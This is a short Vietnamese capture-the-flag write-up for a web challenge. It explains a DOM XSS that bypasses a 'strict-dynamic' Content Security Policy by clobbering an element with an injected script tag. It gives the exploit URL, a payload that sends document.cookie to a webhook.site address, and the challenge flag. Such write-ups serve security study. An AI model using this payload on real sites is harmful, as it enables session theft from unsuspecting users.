## Recon
dính DOM XSS
```javascript
 <script nonce=3b3c6176071ada9e40e78f8cc6291ae6>
    window.addEventListener("load", function() {
      var name_elem = document.getElementById("name");
      name_elem.innerHTML = `${location.hash.slice(1)} is my name !`;
    });
 </script>
  <pre id="name"></pre>
```

`{{ param | safe }}` dính ở đây dùng `safe`<br>

CSP : `default-src 'self'; img-src https://dreamhack.io; style-src 'self' 'unsafe-inline'; script-src 'self' 'nonce-{nonce}' 'strict-dynamic`.

Tận dụng `strict-dynamic` để bypass . Theo cơ chế `strict-dynamic`, script con được tạo bởi script đáng tin cậy sẽ được tin tưởng và thực thi, bất kể nó không có nonce.

Xử dụng DOM clobering để `document.getElementById("name")` trả về phần từ mà chúng ta controll. 

## Khai thác:
`http://localhost:8000/vuln?param=%3Cscript%20id=%27name%27%3E%3C/script%3E#alert('quandz')//` để triger XSS khi load trang.<br>
![](image/2026-12-06-22-11-24.png)<br>

lấy cookie: 
```
param: <script id="name"></script>
phần saU: #location.href='https://webhook.site/19c8964a-e38a-4a6f-9041-1ac9c4c7b1a1/?c='+document.cookie//
```

vì script được tạo do thẻ script có nonce phù hợp nên thẻ con do nó tạo cũng hoàn toàn được tin tưởng.<br>
flag:`DH{f246f75f094da605e087bb5c0916c0d2}`